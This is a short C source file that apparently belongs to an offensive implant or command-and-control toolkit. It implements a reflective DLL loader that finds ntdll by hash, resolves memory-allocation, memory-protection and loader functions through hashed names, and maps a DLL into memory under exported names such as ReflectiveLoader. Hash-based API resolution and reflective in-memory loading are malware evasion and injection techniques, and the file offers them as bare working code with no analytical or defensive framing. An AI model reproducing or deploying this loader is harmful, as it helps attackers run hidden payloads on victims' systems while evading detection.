#include <MugenReflectiveMap.h>
#include <Native.h>
#include <ntdef.h>

DLLEXPORT VOID KaynLoader( LPVOID lpParameter )
{
    INSTANCE Instance        = { 0 };
    HMODULE  KaynLibraryLdr  = NULL;
    PVOID    StartAddress    = NULL;

    StartAddress   = RVA2VA( PVOID, KCharStringToWCharString, 0x70 );
    KaynLibraryLdr = KaynCaller( StartAddress );

    Instance.Modules.Ntdll = ( UINT_PTR ) KGetModuleByHash( NTDLL_HASH );

    Instance.Win32.LdrLoadDll = KGetProcAddressByHash( &Instance, ( PVOID ) Instance.Modules.Ntdll, SYS_LDRLOADDLL, 0 );
    Instance.Win32.NtAllocateVirtualMemory = KGetProcAddressByHash( &Instance, ( PVOID ) Instance.Modules.Ntdll, SYS_NTALLOCATEVIRTUALMEMORY, 0 );
    Instance.Win32.NtProtectVirtualMemory  = KGetProcAddressByHash( &Instance, ( PVOID ) Instance.Modules.Ntdll, SYS_NTPROTECTEDVIRTUALMEMORY, 0 );
    Instance.Win32.NtFlushInstructionCache = KGetProcAddressByHash( &Instance, ( PVOID ) Instance.Modules.Ntdll, SYS_NTFLUSHINSTRUCTIONCACHE, 0 );

    MugenReflectiveMapDll( &Instance, KaynLibraryLdr, lpParameter );
}

DLLEXPORT VOID ReflectiveLoader( LPVOID lpParameter )
{
    KaynLoader( lpParameter );
}

DLLEXPORT VOID MugenLoader( LPVOID lpParameter )
{
    KaynLoader( lpParameter );
}